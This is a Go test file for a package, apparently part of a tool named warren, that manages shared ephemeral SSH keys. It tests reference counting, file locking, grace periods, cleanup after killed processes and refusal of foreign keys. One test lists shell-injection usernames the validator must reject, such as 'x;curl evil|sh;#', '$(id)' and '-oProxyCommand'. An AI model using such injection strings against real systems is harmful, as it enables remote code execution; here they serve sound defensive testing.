package sshkey

import (
	"errors"
	"os"
	"path/filepath"
	"runtime"
	"strconv"
	"sync"
	"testing"
	"time"
)

func TestValidUserRejectsShellSyntax(t *testing.T) {
	for _, ok := range []string{"ec2-user", "ubuntu", "admin", "kali", "svc_app.1", "_x"} {
		if !ValidUser(ok) {
			t.Errorf("%q rejected", ok)
		}
	}
	for _, bad := range []string{"", "x;curl evil|sh;#", "a b", "$(id)", "-oProxyCommand", "`x`", "a'b", "root\n"} {
		if ValidUser(bad) {
			t.Errorf("%q accepted", bad)
		}
	}
	if err := CheckUser("x;y", "the ssh-user tag"); err == nil {
		t.Error("CheckUser accepted shell syntax")
	}
}

func TestSharedReusesTheKeyWhileAnyConnectionIsOpen(t *testing.T) {
	path := filepath.Join(t.TempDir(), "box")
	var pushed []string
	push := func(pub string) error { pushed = append(pushed, pub); return nil }
	r1, err := Shared(path, push)
	if err != nil {
		t.Fatal(err)
	}
	// Even long after: ssh preloads an existing IdentityFile at startup, so replacing the key
	// under a starting connection makes it offer one key and sign with another.
	old := time.Now().Add(-time.Hour)
	_ = os.Chtimes(path, old, old)
	r2, err := Shared(path, push)
	if err != nil {
		t.Fatal(err)
	}
	if len(pushed) != 2 || pushed[0] != pushed[1] {
		t.Fatalf("an existing key must be reused and pushed again, never replaced: %q", pushed)
	}
	r1()
	if _, err := os.Stat(path); err != nil {
		t.Fatal("deleted the key while another connection was still open")
	}
	r2()
	r2() // idempotent
	if _, err := os.Stat(path); !errors.Is(err, os.ErrNotExist) {
		t.Error("the last connection to close must delete the key")
	}
	r3, err := Shared(path, push)
	if err != nil {
		t.Fatal(err)
	}
	defer r3()
	if pushed[2] == pushed[0] {
		t.Error("a connection after all others closed must get a fresh key")
	}
}

func TestSharedConcurrentConnectionsAgreeOnOneKey(t *testing.T) {
	path := filepath.Join(t.TempDir(), "box")
	var mu sync.Mutex
	seen := map[string]bool{}
	var releases []func()
	var wg sync.WaitGroup
	for i := 0; i < 8; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			r, err := Shared(path, func(pub string) error {
				mu.Lock()
				seen[pub] = true
				mu.Unlock()
				return nil
			})
			if err != nil {
				t.Error(err)
				return
			}
			mu.Lock()
			releases = append(releases, r)
			mu.Unlock()
		}()
	}
	wg.Wait()
	if len(seen) != 1 {
		t.Errorf("%d different keys pushed for one shared file; concurrent logins would read the wrong one", len(seen))
	}
	if pub, err := PublicFromPrivate(path); err != nil || !seen[pub] {
		t.Errorf("file holds a key that was never pushed (%v)", err)
	}
	for _, r := range releases {
		r()
	}
	if _, err := os.Stat(path); !errors.Is(err, os.ErrNotExist) {
		t.Error("key left behind after every connection closed")
	}
}

func TestSharedSweepsRegistrationsOfDeadProcesses(t *testing.T) {
	path := filepath.Join(t.TempDir(), "box")
	r, err := Shared(path, func(string) error { return nil })
	if err != nil {
		t.Fatal(err)
	}
	// A proxy killed with SIGKILL never deregisters. Pid 0x7ffffffe is not a running process.
	_ = os.WriteFile(filepath.Join(path+".users", "2147483646-dead"), nil, 0o600)
	r()
	if _, err := os.Stat(path); !errors.Is(err, os.ErrNotExist) {
		t.Error("a dead process's registration kept the key alive")
	}
}

func TestSharedFailedPushIsReportedAndLeavesNothing(t *testing.T) {
	path := filepath.Join(t.TempDir(), "box")
	want := errors.New("denied")
	if _, err := Shared(path, func(string) error { return want }); !errors.Is(err, want) {
		t.Errorf("got %v", err)
	}
	for _, p := range []string{path, path + ".users"} {
		if _, err := os.Stat(p); !errors.Is(err, os.ErrNotExist) {
			t.Errorf("%s left behind after a failed push", filepath.Base(p))
		}
	}
}

func TestWithLockExcludesAndSurvivesAKilledHolder(t *testing.T) {
	lock := filepath.Join(t.TempDir(), "x.lock")
	inside := make(chan struct{})
	leave := make(chan struct{})
	go func() {
		_ = withLock(lock, func() error { close(inside); <-leave; return nil })
	}()
	<-inside
	entered := make(chan struct{})
	go func() {
		_ = withLock(lock, func() error { close(entered); return nil })
	}()
	select {
	case <-entered:
		t.Fatal("two holders inside the lock at once")
	case <-time.After(200 * time.Millisecond):
	}
	close(leave)
	select {
	case <-entered:
	case <-time.After(3 * time.Second):
		t.Fatal("waiter never got the lock after the holder left")
	}
	// A lock file left on disk (a holder killed outright) is not a held lock: the OS lock
	// died with the process, so the next caller goes straight in.
	if err := withLock(lock, func() error { return nil }); err != nil {
		t.Fatal(err)
	}
}

func TestReleaseFromTwoGoroutinesFinishesCleanupBeforeEitherReturns(t *testing.T) {
	path := filepath.Join(t.TempDir(), "box")
	c, err := Join(path)
	if err != nil {
		t.Fatal(err)
	}
	if err := c.Push(func(string) error { return nil }); err != nil {
		t.Fatal(err)
	}
	var wg sync.WaitGroup
	for i := 0; i < 2; i++ {
		wg.Add(1)
		go func() { defer wg.Done(); c.Release() }()
	}
	wg.Wait()
	if _, err := os.Stat(path); !errors.Is(err, os.ErrNotExist) {
		t.Error("key left behind")
	}
}

func TestPushDoesNotHoldTheLockAcrossTheNetworkCall(t *testing.T) {
	path := filepath.Join(t.TempDir(), "box")
	a, _ := Join(path)
	inPush := make(chan struct{})
	unblock := make(chan struct{})
	go func() {
		_ = a.Push(func(string) error { close(inPush); <-unblock; return nil })
	}()
	<-inPush
	// While A's (slow) push is in flight, B must be able to join and push the same key.
	done := make(chan error, 1)
	go func() {
		b, err := Join(path)
		if err == nil {
			err = b.Push(func(string) error { return nil })
			b.Release()
		}
		done <- err
	}()
	select {
	case err := <-done:
		if err != nil {
			t.Fatal(err)
		}
	case <-time.After(3 * time.Second):
		t.Fatal("a second connection was blocked behind another's SendSSHPublicKey")
	}
	close(unblock)
	a.Release()
}

func TestJoinSweepsDeadRegistrationsButKeepsTheKey(t *testing.T) {
	path := filepath.Join(t.TempDir(), "box")
	a, _ := Join(path)
	_ = a.Push(func(string) error { return nil })
	before, _ := PublicFromPrivate(path)
	// a was "killed": its registration stays, its process is gone (fake a dead pid).
	_ = os.Rename(a.me, filepath.Join(a.users, "2147483646-dead"))
	b, err := Join(path)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(filepath.Join(a.users, "2147483646-dead")); !errors.Is(err, os.ErrNotExist) {
		t.Error("Join did not sweep a dead registration")
	}
	var pushed string
	_ = b.Push(func(p string) error { pushed = p; return nil })
	if pushed != before {
		t.Error("a leftover key must be reused (ssh may have preloaded it), not replaced")
	}
	b.Release()
	if _, err := os.Stat(path); !errors.Is(err, os.ErrNotExist) {
		t.Error("the leftover key outlived the connection that inherited it")
	}
}

func TestMain(m *testing.M) {
	releaseGrace = 20 * time.Millisecond
	os.Exit(m.Run())
}

func TestNeverTouchesAKeyWarrenDidNotMake(t *testing.T) {
	path := filepath.Join(t.TempDir(), "id_ed25519")
	theirs, _ := Ephemeral("their real key")
	_ = os.WriteFile(path, theirs.PrivatePEM, 0o600)
	if _, err := Join(path); err == nil {
		t.Error("Join accepted someone else's key file")
	}
	// And under the lock, for a key that appears after Join.
	_ = os.Remove(path)
	c, err := Join(path)
	if err != nil {
		t.Fatal(err)
	}
	_ = os.WriteFile(path, theirs.PrivatePEM, 0o600)
	pushed := false
	err = c.Push(func(string) error { pushed = true; return nil })
	if err == nil || pushed {
		t.Error("used someone else's key file as warren's ephemeral key")
	}
	c.Release()
	if b, _ := os.ReadFile(path); string(b) != string(theirs.PrivatePEM) {
		t.Fatal("deleted or overwrote a key warren did not make")
	}
}

func TestAJoinDuringTheGraceKeepsTheKey(t *testing.T) {
	old := releaseGrace
	releaseGrace = 300 * time.Millisecond
	defer func() { releaseGrace = old }()
	path := filepath.Join(t.TempDir(), "box")
	a, _ := Join(path)
	_ = a.Push(func(string) error { return nil })
	released := make(chan struct{})
	go func() { a.Release(); close(released) }()
	time.Sleep(50 * time.Millisecond) // a is last out and waiting out the grace
	b, err := Join(path)              // b's ssh has started and may have read the key
	if err != nil {
		t.Fatal(err)
	}
	_ = b.Push(func(string) error { return nil })
	<-released
	if _, err := os.Stat(path); err != nil {
		t.Fatal("the key was deleted under a connection that joined during the grace")
	}
	b.Release()
	if _, err := os.Stat(path); !errors.Is(err, os.ErrNotExist) {
		t.Error("key outlived its last connection")
	}
}

func TestPrivateConnSkipsTheGrace(t *testing.T) {
	old := releaseGrace
	releaseGrace = 2 * time.Second
	defer func() { releaseGrace = old }()
	path := filepath.Join(t.TempDir(), "id")
	c, _ := Join(path)
	c.Private()
	_ = c.Push(func(string) error { return nil })
	start := time.Now()
	c.Release()
	if time.Since(start) > time.Second {
		t.Error("a private (per-connection) key waited out the shared grace; it stalls the TUI")
	}
	if _, err := os.Stat(path); !errors.Is(err, os.ErrNotExist) {
		t.Error("private key not deleted")
	}
}

// Shared is Join then Push: the shape most tests want.
func Shared(path string, push func(pub string) error) (release func(), err error) {
	c, err := Join(path)
	if err != nil {
		return nil, err
	}
	if err := c.Push(push); err != nil {
		c.Release()
		return nil, err
	}
	return c.Release, nil
}

func TestRegistrationNotRefreshedIsDeadEvenIfThePidIsAlive(t *testing.T) {
	old := staleAfter
	staleAfter = time.Minute
	defer func() { staleAfter = old }()
	path := filepath.Join(t.TempDir(), "box")
	c, _ := Join(path)
	_ = c.Push(func(string) error { return nil })
	// A killed proxy whose pid was reused by this (live) test process, last refreshed long ago.
	ghost := filepath.Join(c.users, strconv.Itoa(os.Getpid())+"-ghost")
	_ = os.WriteFile(ghost, nil, 0o600)
	long := time.Now().Add(-time.Hour)
	_ = os.Chtimes(ghost, long, long)
	c.Release()
	if _, err := os.Stat(path); !errors.Is(err, os.ErrNotExist) {
		t.Error("a stale registration on a reused pid kept the key on disk")
	}
}

func TestAConnectionThatNeverPushedStillWaitsTheGrace(t *testing.T) {
	path := filepath.Join(t.TempDir(), "box")
	a, _ := Join(path)
	_ = a.Push(func(string) error { return nil })
	_ = os.Remove(a.me) // A has deregistered and is waiting out its grace
	b, _ := Join(path)  // B fails before pushing (e.g. needs a sign-in)
	b.grace = 200 * time.Millisecond
	done := make(chan struct{})
	go func() { b.Release(); close(done) }()
	time.Sleep(50 * time.Millisecond)
	c, _ := Join(path) // C's ssh read the key; its proxy registers inside B's grace
	<-done
	if _, err := os.Stat(path); err != nil {
		t.Error("a connection that never pushed deleted the key without waiting the grace")
	}
	c.Release()
}

func TestTheLastConnectionDeletesTheKeyEvenIfItNeverPushed(t *testing.T) {
	path := filepath.Join(t.TempDir(), "box")
	a, _ := Join(path)
	b, _ := Join(path)
	_ = a.Push(func(string) error { return nil })
	a.Release() // not last: keeps the key
	b.Release() // last, never pushed
	if _, err := os.Stat(path); !errors.Is(err, os.ErrNotExist) {
		t.Error("the key outlived every session")
	}
}

func TestHeartbeatRecreatesASweptRegistration(t *testing.T) {
	old := heartbeat
	heartbeat = 20 * time.Millisecond
	defer func() { heartbeat = old }()
	c, _ := Join(filepath.Join(t.TempDir(), "box"))
	defer c.Release()
	_ = os.Remove(c.me) // swept as stale after a long sleep
	time.Sleep(100 * time.Millisecond)
	if _, err := os.Stat(c.me); err != nil {
		t.Error("heartbeat did not restore a live connection's registration")
	}
}

func TestSSHConfigPathOnWindowsUsesForwardSlashes(t *testing.T) {
	got, err := SSHConfigPathFor(`\\server\share\id`, "windows")
	if err != nil || got != "//server/share/id" {
		t.Errorf("UNC path = %q, %v; ssh's tokenizer would drop a leading backslash", got, err)
	}
	got, _ = SSHConfigPathFor(`C:\Users\a b\100%\id`, "windows")
	if got != "C:/Users/a b/100%%/id" {
		t.Errorf("got %q", got)
	}
	if _, err := SSHConfigPathFor(`/home/a\b/id`, "linux"); err == nil {
		t.Error("a backslash outside Windows must be refused")
	}
}

func TestOwnershipStaysWithAKeyThatCouldNotBeDeleted(t *testing.T) {
	if runtime.GOOS == "windows" || os.Geteuid() == 0 {
		t.Skip("uses directory permissions to make the delete fail")
	}
	dir := t.TempDir()
	path := filepath.Join(dir, "id")
	_ = os.WriteFile(path, []byte("k"), 0o600)
	_ = os.WriteFile(path+ownedSuffix, nil, 0o600)
	users := path + ".users"
	_ = os.MkdirAll(users, 0o700)
	_ = os.Chmod(dir, 0o500) // nothing in dir can be removed
	defer os.Chmod(dir, 0o700)
	_ = leave(path, users, filepath.Join(users, "me"))
	_ = os.Chmod(dir, 0o700)
	if _, err := os.Stat(path + ownedSuffix); err != nil {
		t.Error("the marker went while the key stayed: the next connection would refuse the key")
	}
}

func TestJoinRefusesSomeonesKeyWithoutLeavingFiles(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "id_ed25519")
	_ = os.WriteFile(path, []byte("theirs"), 0o600)
	if _, err := Join(path); err == nil {
		t.Fatal("joined a key warren didn't make")
	}
	if entries, _ := os.ReadDir(dir); len(entries) != 1 {
		t.Errorf("left files beside the user's key: %v", entries)
	}
}

func TestAnUnreadableKeyInUseIsNotReplaced(t *testing.T) {
	path := filepath.Join(t.TempDir(), "box")
	a, _ := Join(path)
	_ = a.Push(func(string) error { return nil })
	_ = os.WriteFile(path, []byte("unreadable for now"), 0o600) // a transient read failure
	b, _ := Join(path)
	if err := b.Push(func(string) error { return nil }); err == nil {
		t.Error("replaced a key another live connection may be using")
	}
	b.Release()
	a.Release()
}

func TestAnUnreadableKeyNobodyUsesIsReplaced(t *testing.T) {
	path := filepath.Join(t.TempDir(), "box")
	_ = os.WriteFile(path+ownedSuffix, nil, 0o600)
	_ = os.WriteFile(path, []byte("garbage"), 0o600)
	c, _ := Join(path)
	defer c.Release()
	if err := c.Push(func(string) error { return nil }); err != nil {
		t.Errorf("a broken key with no other user should be replaced: %v", err)
	}
}

func TestJoinExistingNeverRecreatesTheDirectory(t *testing.T) {
	dir := filepath.Join(t.TempDir(), "gone")
	if _, err := JoinExisting(filepath.Join(dir, "id")); err == nil {
		t.Error("joined a key in a directory that no longer exists")
	}
	if _, err := os.Stat(dir); err == nil {
		t.Error("recreated the TUI's deleted directory")
	}
}

func TestAKeyBeingDeletedIsNotSomeoneElses(t *testing.T) {
	// The last connection's cleanup lands between the two looks: key seen, then both gone.
	looks := 0
	if foreignKey("k", func(string) bool { looks++; return looks == 1 }) {
		t.Error("warren's own key, deleted mid-check, was refused as someone else's")
	}
	if !foreignKey("k", func(p string) bool { return p == "k" }) {
		t.Error("a key without warren's marker must be refused")
	}
}

func TestAConnectionOnAnotherMachineKeepsTheKey(t *testing.T) {
	path := filepath.Join(t.TempDir(), "id")
	c, err := Join(path)
	if err != nil {
		t.Fatal(err)
	}
	c.grace = 0
	if err := c.Push(func(string) error { return nil }); err != nil {
		t.Fatal(err)
	}
	other := filepath.Join(c.users, "2147483646-aabbccdd-otherhost") // no such pid here
	if err := os.WriteFile(other, nil, 0o600); err != nil {
		t.Fatal(err)
	}
	c.Release()
	if _, err := os.Stat(path); err != nil {
		t.Fatal("deleted a key a live connection on another machine is using")
	}
	// Its heartbeat stopped: dead, so the next connection to close cleans up.
	old := time.Now().Add(-2 * staleAfter)
	_ = os.Chtimes(other, old, old)
	c2, err := Join(path)
	if err != nil {
		t.Fatal(err)
	}
	c2.grace = 0
	c2.Release()
	if _, err := os.Stat(path); !errors.Is(err, os.ErrNotExist) {
		t.Error("a stale registration from another machine kept the key on disk")
	}
}
